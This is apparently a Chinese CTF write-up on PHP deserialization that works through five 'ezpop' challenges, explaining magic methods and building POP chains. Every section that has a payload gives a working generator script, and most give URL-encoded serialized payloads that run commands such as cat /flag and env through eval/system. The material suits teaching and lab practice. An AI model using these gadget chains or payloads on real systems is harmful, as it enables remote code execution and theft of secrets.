---
title: "EZPOP部分"
tags:
  - ctf
  - 青岑CTF
  - web部分
---

# EZPOP部分

>通过做题学习一下php反序列化

## ezpop

源码如下:
```php
<?php  
$flag = file_get_contents("/flag");  
class ShowFlag {  
    public $show = false;  
  
    public function __destruct() {  
        if ($this->show) {  
            echo $GLOBALS['flag'];  
        }  
    }  
}  
  
highlight_file(__FILE__);  
  
if (isset($_GET['data'])) {    unserialize($_GET['data']);  
}  
?>
```

注意到这里有魔术方法`__destruct()`:只要对象没有任何变量引用,就会被摧毁,从而触发`__destruct()`

也就是说,这里只需要上传序列化后的对象`ShowFlag`,且其中的属性`show`的值为`true`,就可以echo出flag

payload获取:
```php
<?php
// $flag = file_get_contents("/flag");
class ShowFlag {
    public $show = true;

    // public function __destruct() {
    //     if ($this->show) {
    //         echo $GLOBALS['flag'];
    //     }
    // }
}

// highlight_file(__FILE__);

// if (isset($_GET['data'])) {
//     unserialize($_GET['data']);
// }
$a=new ShowFlag();
echo serialize($a);
?>
```
运行得到:
```payload
O:8:"ShowFlag":1:{s:4:"show";b:1;}
```
上传即可得到flag

>[!note]
这里的`$GLOBALS`是一个**超全局变量**,本质是一个**关联数组**, 保存着当前脚本全局作用域中所有已经定义的变量
`file_get_contents()`函数用于**将整个文件读入一个字符串**

## ezpop_1

源码如下：
```php
<?php
class ShowFlag {
    public $show = false;
    public $code = "";

    public function __destruct() {
        if ($this->show) {
            eval($this->code);
        }
    }
}
if (isset($_COOKIE["data"])) {
    unserialize($_COOKIE["data"]);
}
highlight_file(__FILE__);
```
这里注意使用cookie传参即可;同时本地存储的flag在根目录下,ls /就可以找到.
payload脚本:
```php
<?php

class ShowFlag {
    public $show;
    public $code = "system('cat /flag');";

    // public function __destruct() {
    //     if ($this->show) {
    //         eval($this->code);
    //     }
    // }
}

// if (isset($_COOKIE["data"])) {
//     unserialize($_COOKIE["data"]);
// }
$s=new ShowFlag();
$s->show=true;
echo urlencode(serialize($s));
```
完整payload:
```text
data=O%3A8%3A%22ShowFlag%22%3A2%3A%7Bs%3A4%3A%22show%22%3Bb%3A1%3Bs%3A4%3A%22code%22%3Bs%3A20%3A%22system%28%27cat+%2Fflag%27%29%3B%22%3B%7D
```

## ezpop_2

源码如下
```php
<?php  
$flag = file_get_contents("/flag");  
  
class Fracture {  
    public $delegate;  
  
    public function __destruct() {  
        if ($this->delegate) {            
        $this->delegate->disperse();  
        }  
    }  
}  
  
class Specter {  
    public $latch = false;  
  
    public function __toString() {  
        if ($this->latch) {  
            return $GLOBALS['flag'];  
        }  
        return "no";  
    }  
}  
  
class Thunk {  
    public $operand;  
  
    public function __invoke() {  
        echo $this->operand;  
    }  
}  
  
class Conduit {  
    public $handler;  
  
    public function disperse() {        $f = $this->handler;  
        return $f();  
    }  
}  
  
highlight_file(__FILE__);  
  
if (isset($_COOKIE['data'])) {    unserialize($_COOKIE['data']);  
}  
?>
```

本题需要我们构造出一条**pop链**,先理清所有对象:

入口应该是`Fracture`:其中的`__destruct()`会在对象销毁时调用,使得其中的属性`delegate`被调用

之后是`Thunk`:其中的魔术方法`__invoke()`**当对象被当作函数调用时**就会调用,在上一条链中我们給`delegate`赋值一个**方法**,这时就会尝试调用这个方法中的`__invoke()`方法

进入对象`Thunk`后,就要尝试进入最后的对象`Specter`中的`$GLOBALS['flag']`,也就是说,最后的这个`operand`要赋值一个对象`Specter`,同时要注意:对象`Specter`有一个锁`latch`要变成true

最后是构建pop链:
```php
<?php

class Fracture {
    public $delegate;
}

class Specter {
    public $latch = false;

}

class Thunk {
    public $operand;
}

class Conduit {
    public $handler;
}
$specter=new Specter();
$specter->latch=true;#设置锁为true

$s=new Fracture();
$s->delegate=new Conduit();
$s->delegate->handler=new Thunk();
$s->delegate->handler->operand=$specter;

echo urlencode(serialize($s));
?>
```
最后注意用cookie上传即可
序列化链:
```text
O%3A8%3A%22Fracture%22%3A1%3A%7Bs%3A8%3A%22delegate%22%3BO%3A7%3A%22Conduit%22%3A1%3A%7Bs%3A7%3A%22handler%22%3BO%3A5%3A%22Thunk%22%3A1%3A%7Bs%3A7%3A%22operand%22%3BO%3A7%3A%22Specter%22%3A1%3A%7Bs%3A5%3A%22latch%22%3Bb%3A1%3B%7D%7D%7D%7D
```

## ezpop_3

源码：
```php
<?php  
class Chrysalis {  
    public $vector;  
  
    public function __wakeup() {  
        if ($this->vector) {            
        $this->vector->catalyze();  
        }  
    }  
  
    public function __destruct() {  
        if ($this->vector) {            
        $this->vector->expunge();  
        }  
    }  
}  
  
class Pulsar {  
    public $token;  
  
    public function __invoke() {  
        echo $this->token;  
    }  
}  
  
  
class Stratum {  
    public $binding;  
  
    public function __call($name, $args) {        
	    $f = $this->binding->$name;  
        return $f();  
    }  
}  
  
class Lattice {  
    public $facet;  
  
    public function expunge() {  
        if ($this->facet instanceof Sluice) {            
        $this->facet->drain();  
        }  
    }  
  
    public function catalyze() {  
        if ($this->facet) {            
        $this->facet->surge();  
        }  
    }  
}  
  
class Lexicon {  
    public $ambit;  
  
    public function __get($name) {  
        return $this->ambit;  
    }  
}  
  
  
class Mirage {  
    public $latch = false;  
    public $a;  
  
    public function __toString() {  
        if ($this->latch) {  
            eval($this->a);  
            return '';  
        }  
        return "no";  
    }  
}  
  
class Sluice {  
    public function drain() {  
        echo "decoy end\n";  
    }  
}  
  
highlight_file(__FILE__);  
  
if (isset($_GET['data'])) {    
	unserialize($_GET['data']);  
}  
?>
```

`isntanceof`**判断一个对象是否是某个类的实例**的运算符

`__call()`**当一个对象调用一个不存在或是不可访问的方法**时自动调用

`__get()`当**访问一个不存在或不可访问（private/protected）的属性**时，PHP 会自动调用它来兜底0

这题的链条比较复杂:

```pop
Chrysalis::__wakeup()
->Lattice::catalyze()
->Stratum::__call("surge") #传入一个不存在的方法
->Lexicon::__get("surge") #传入一个不存在的属性
->Pulsar::__invoke() #一个对象被当作函数调用
->Mirage::__toString() #echo一个类,导致类被当作字符串
```

脚本如下:

```php
<?php
class Chrysalis {
    public $vector;
}

class Pulsar {
    public $token;
}


class Stratum {
    public $binding;
}

class Lattice {
    public $facet;
}

class Lexicon {
    public $ambit;
}

class Mirage {
    public $latch = false;
    public $a;
}

class Sluice {
}

$Mirage=new Mirage();
$Mirage->latch=true;
$Mirage->a="system('env');";

$Pulsar=new Pulsar();
$Pulsar->token=$Mirage;

$Lexicon=new Lexicon();
$Lexicon->ambit=$Pulsar;

$Stratum=new Stratum();
$Stratum->binding=$Lexicon;

$Lattice=new Lattice();
$Lattice->facet=$Stratum;

$Chrysalis=new Chrysalis();
$Chrysalis->vector=$Lattice;

echo urlencode(serialize($Chrysalis));
?>
```
输出:
```text
O%3A9%3A%22Chrysalis%22%3A1%3A%7Bs%3A6%3A%22vector%22%3BO%3A7%3A%22Lattice%22%3A1%3A%7Bs%3A5%3A%22facet%22%3BO%3A7%3A%22Stratum%22%3A1%3A%7Bs%3A7%3A%22binding%22%3BO%3A7%3A%22Lexicon%22%3A1%3A%7Bs%3A5%3A%22ambit%22%3BO%3A6%3A%22Pulsar%22%3A1%3A%7Bs%3A5%3A%22token%22%3BO%3A6%3A%22Mirage%22%3A2%3A%7Bs%3A5%3A%22latch%22%3Bb%3A1%3Bs%3A1%3A%22a%22%3Bs%3A14%3A%22system%28%27env%27%29%3B%22%3B%7D%7D%7D%7D%7D%7D
```
只要能够构成出一条比较清晰的pop链,后面的脚本都比较好弄了(应该)

## ezpop_4

源码：
```php
<?php  
error_reporting(0);  
  
class ObsidianSanctum {  
    public $note = "guest";  
    public $flareValue = "";  
    protected $gate = "";  
    private $echoer;  
  
    public function __destruct() {  
        if (md5(md5($this->note)) == md5($this->gate)) {  
            if (isset($this->echoer)) {                $this->echoer->flare = $this->flareValue;  
            }  
        }  
    }  
}  
  
class SpectralPrism {  
    public $engine;  
    public $payload;  
  
    public function __set($name, $value) {  
        if ($name === "flare" && $value === "ignite") {            
        $runner = $this->engine;  
            if (is_callable($runner)) {                
            $runner($this->payload);  
            } else {  
                die("Denied.\n");  
            }  
        }  
    }  
}  
  
class RuntimeScript {  
    public function __invoke($source) {  
        if (!is_string($source)) {  
            die("Denied.\n");  
        }  
        eval($source);  
    }  
}  
  
highlight_file(__FILE__);  
  
if (isset($_GET['data'])) {    
unserialize($_GET['data']);  
}  
?>
```

这里有一个魔术方法`__set()`会在给**不可访问**(protected/private)方法**或不存在**的属性赋值时自动调用

php内置函数`is_callable()`,用来**判断一个变量是否可以被作为函数/方法调用**.

有点难，先把payload的生成源码发出来：
```php
<?php
class ObsidianSanctum {
    public $note = "guest";
    public $flareValue = "ignite";   // 触发 __set 的值
    protected $gate;
    private $echoer;

    public function __construct() {
        $this->gate = md5($this->note);
        $this->echoer = new SpectralPrism();
    }
}

class SpectralPrism {
    public $engine;
    public $payload;

    public function __construct() {
        $this->engine  = new RuntimeScript();
        $this->payload = 'system("env");'; 
    }
}

class RuntimeScript {}

$obj = new ObsidianSanctum();
echo urlencode(serialize($obj));
?>
```

